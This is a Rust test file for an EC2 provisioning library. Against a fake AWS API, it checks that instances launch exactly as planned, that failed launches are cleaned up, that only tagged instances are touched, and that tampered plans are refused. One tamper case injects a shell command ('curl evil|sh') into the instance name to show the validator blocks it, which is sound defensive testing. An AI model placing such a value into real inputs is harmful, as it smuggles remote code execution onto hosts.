//! R1 gate: `apply` against a fake EC2 does exactly what the confirmed plan says, in order, and nothing else;
//! failures cost nothing; start and destroy act only on instances that carry the Cordata tag.

use std::sync::Mutex;

use remote_ec2::{AmiFilter, BoxFuture, BoxRecord, BoxSpec, Ec2Api, Ec2Provisioner, Instance, InstanceState, LaunchRequest, ProvisionError, TAG_KEY, TAG_VALUE, plan};

#[derive(Default)]
struct Fake {
    calls: Mutex<Vec<String>>,
    launched: Mutex<Option<LaunchRequest>>,
    image: Option<String>,
    /// How many `describe`s before the instance is healthy (`None`: never).
    healthy_after: Option<usize>,
    describes: Mutex<usize>,
    tagged: bool,
    describe_fails: bool,
    metadata_fails: bool,
}

impl Fake {
    fn new() -> Self {
        Self { image: Some("ami-debian13".into()), healthy_after: Some(2), tagged: true, ..Self::default() }
    }
    fn calls(&self) -> Vec<String> {
        self.calls.lock().unwrap().clone()
    }
    fn note(&self, call: String) {
        self.calls.lock().unwrap().push(call);
    }
}

impl Ec2Api for Fake {
    fn find_image<'a>(&'a self, filter: &'a AmiFilter) -> BoxFuture<'a, Result<Option<String>, String>> {
        self.note(format!("find_image {} {}", filter.owner, filter.name));
        Box::pin(async move { Ok(self.image.clone()) })
    }
    fn run_instance<'a>(&'a self, request: &'a LaunchRequest) -> BoxFuture<'a, Result<String, String>> {
        self.note("run_instance".into());
        *self.launched.lock().unwrap() = Some(request.clone());
        Box::pin(async { Ok("i-0abc".to_owned()) })
    }
    fn describe<'a>(&'a self, id: &'a str) -> BoxFuture<'a, Result<Option<Instance>, String>> {
        self.note(format!("describe {id}"));
        if self.describe_fails {
            return Box::pin(async { Err("throttled".to_owned()) });
        }
        let mut n = self.describes.lock().unwrap();
        *n += 1;
        let healthy = self.healthy_after.is_some_and(|after| *n > after);
        let tags = if self.tagged { vec![(TAG_KEY.to_owned(), TAG_VALUE.to_owned())] } else { vec![] };
        let state = if healthy { InstanceState::Running } else { InstanceState::Pending };
        let instance = Instance { id: id.to_owned(), state, tags, healthy };
        Box::pin(async move { Ok(Some(instance)) })
    }
    fn start<'a>(&'a self, id: &'a str) -> BoxFuture<'a, Result<(), String>> {
        self.note(format!("start {id}"));
        Box::pin(async { Ok(()) })
    }
    fn terminate<'a>(&'a self, id: &'a str) -> BoxFuture<'a, Result<(), String>> {
        self.note(format!("terminate {id}"));
        Box::pin(async { Ok(()) })
    }
    fn disable_metadata<'a>(&'a self, id: &'a str) -> BoxFuture<'a, Result<(), String>> {
        self.note(format!("disable_metadata {id}"));
        let fails = self.metadata_fails;
        Box::pin(async move { if fails { Err("denied".to_owned()) } else { Ok(()) } })
    }
}

fn spec() -> BoxSpec {
    BoxSpec::new("box", "us-east-1", "sg-0123456789abcdef0", "https://example.invalid/cordata.tar.gz", &"cd".repeat(32))
}

const KEY: &str = "tskey-auth-fake-0123456789";

/// A provisioner over `fake` that does not wait between status checks.
fn quick(fake: Fake) -> Ec2Provisioner<Fake> {
    let mut p = Ec2Provisioner::new(fake);
    p.wait = Box::new(|| Box::pin(async {}));
    p
}

#[tokio::test]
async fn apply_launches_what_was_confirmed_then_shuts_the_metadata_endpoint() {
    let provisioner = quick(Fake::new());
    let record = provisioner.apply(&plan(&spec()).unwrap().confirm(), KEY).await.unwrap();
    assert_eq!(record, BoxRecord { name: "box".into(), region: "us-east-1".into(), instance_id: "i-0abc".into() });
    let fake = provisioner.api();
    let calls = fake.calls();
    assert_eq!(calls.first().unwrap(), "find_image 136693071363 debian-13-arm64-*");
    assert_eq!(calls[1], "run_instance");
    assert_eq!(calls.last().unwrap(), "disable_metadata i-0abc", "metadata goes only after the box is healthy");
    assert_eq!(calls.iter().filter(|c| c.starts_with("describe")).count(), 3);
    let launched = fake.launched.lock().unwrap().clone().unwrap();
    assert_eq!((launched.image_id.as_str(), launched.iam_instance_profile.as_deref(), launched.shutdown_behavior.as_str()), ("ami-debian13", None, "stop"));
    assert!(launched.user_data.contains(KEY) && !launched.user_data.contains("@@TAILSCALE"), "the one-time key is filled in at apply");
}

#[tokio::test]
async fn failures_cost_nothing() {
    let no_image = quick(Fake { image: None, ..Fake::new() });
    assert!(matches!(no_image.apply(&plan(&spec()).unwrap().confirm(), KEY).await, Err(ProvisionError::NoImage(_))));
    assert!(!no_image.api().calls().contains(&"run_instance".to_owned()), "nothing launched");

    let mut never = quick(Fake { healthy_after: None, ..Fake::new() });
    never.health_checks = 3;
    assert!(matches!(never.apply(&plan(&spec()).unwrap().confirm(), KEY).await, Err(ProvisionError::NeverHealthy(_))));
    let calls = never.api().calls();
    assert_eq!(calls.last().unwrap(), "terminate i-0abc", "an instance that never came up is terminated");
    assert!(!calls.iter().any(|c| c.starts_with("disable_metadata")));

    let bad_key = quick(Fake::new());
    assert!(matches!(bad_key.apply(&plan(&spec()).unwrap().confirm(), "short").await, Err(ProvisionError::Key(_))));
    assert!(bad_key.api().calls().is_empty(), "a bad key is refused before any call");
}

#[tokio::test]
async fn start_and_destroy_touch_only_tagged_instances() {
    let record = BoxRecord { name: "box".into(), region: "us-east-1".into(), instance_id: "i-other".into() };
    let foreign = quick(Fake { tagged: false, ..Fake::new() });
    assert!(matches!(foreign.start(&record).await, Err(ProvisionError::NotOurs(_))));
    assert!(matches!(foreign.destroy(&record).await, Err(ProvisionError::NotOurs(_))));
    assert!(!foreign.api().calls().iter().any(|c| c.starts_with("start") || c.starts_with("terminate")));

    let ours = quick(Fake { healthy_after: Some(99), ..Fake::new() });
    ours.start(&record).await.unwrap();
    ours.destroy(&record).await.unwrap();
    let calls = ours.api().calls();
    assert!(calls.contains(&"start i-other".to_owned()) && calls.contains(&"terminate i-other".to_owned()));
}

/// Anything changed after the cost was shown is refused before any call: identity, shutdown, tags, IMDS, the
/// security group, the disk, the type, or a spec field that reaches the launch script.
#[tokio::test]
async fn a_plan_changed_after_its_cost_was_shown_is_refused() {
    let tampers: [fn(&mut remote_ec2::ProvisionPlan); 8] = [
        |p| p.launch.iam_instance_profile = Some("admin".into()),
        |p| p.launch.shutdown_behavior = "terminate".into(),
        |p| p.launch.tags.clear(),
        |p| p.launch.metadata.http_tokens_required = false,
        |p| p.launch.security_group_ids = vec!["sg-open".into()],
        |p| p.launch.disk_encrypted = false,
        |p| p.spec.instance_type = "t3a.medium".into(),
        |p| p.spec.name = "x\ncurl evil|sh".into(),
    ];
    for tamper in tampers {
        let mut p = plan(&spec()).unwrap();
        tamper(&mut p);
        let provisioner = quick(Fake::new());
        assert!(matches!(provisioner.apply(&p.confirm(), KEY).await, Err(ProvisionError::Tampered)));
        assert!(provisioner.api().calls().is_empty(), "nothing was called");
    }
}

/// An API error after the launch terminates the instance and names it, so nothing runs unseen.
#[tokio::test]
async fn an_error_after_launch_terminates_the_instance() {
    for fake in [Fake { describe_fails: true, ..Fake::new() }, Fake { metadata_fails: true, ..Fake::new() }] {
        let provisioner = quick(fake);
        let err = provisioner.apply(&plan(&spec()).unwrap().confirm(), KEY).await.unwrap_err();
        assert!(matches!(&err, ProvisionError::Launched { instance_id, terminated: true, .. } if instance_id == "i-0abc"), "{err}");
        assert_eq!(provisioner.api().calls().last().unwrap(), "terminate i-0abc");
    }
}
